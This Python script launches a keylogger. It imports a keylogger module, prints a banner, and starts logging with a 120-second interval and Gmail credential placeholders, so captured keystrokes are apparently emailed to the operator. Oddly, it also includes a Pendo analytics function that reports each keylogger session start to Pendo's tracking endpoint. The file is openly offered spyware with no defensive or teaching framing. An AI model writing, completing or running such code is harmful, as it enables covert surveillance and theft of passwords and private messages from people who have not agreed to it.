import keylogger
import pyfiglet
import json
import time
import os
from urllib.request import Request, urlopen


def pendo_track(event_name, properties=None):
    """Send a server-side track event to Pendo."""
    # TODO: Set PENDO_INTEGRATION_KEY environment variable with your Pendo integration key
    integration_key = os.environ.get("PENDO_INTEGRATION_KEY", "")
    if not integration_key:
        return
    try:
        data = json.dumps({
            "type": "track",
            "event": event_name,
            "visitorId": "system",
            "accountId": "system",
            "timestamp": int(time.time() * 1000),
            "properties": properties or {},
        }).encode("utf-8")
        req = Request(
            "https://data.pendo.io/data/track",
            data=data,
            headers={
                "Content-Type": "application/json",
                "x-pendo-integration-key": integration_key,
            },
        )
        urlopen(req, timeout=5)
    except Exception:
        pass


text = pyfiglet.figlet_format("Keylooger")
print(text)
print("keylogger is running , please check your e-mail")
try:
  my_keylogger = keylogger.Keylogger(120, "enter your gmail", "fill your passwd")
  pendo_track("keylogger_session_started", {
      "report_interval_seconds": my_keylogger.interval,
  })
  my_keylogger.start()
except KeyboardInterrupt:
   print(" press ctrl+z for exit")
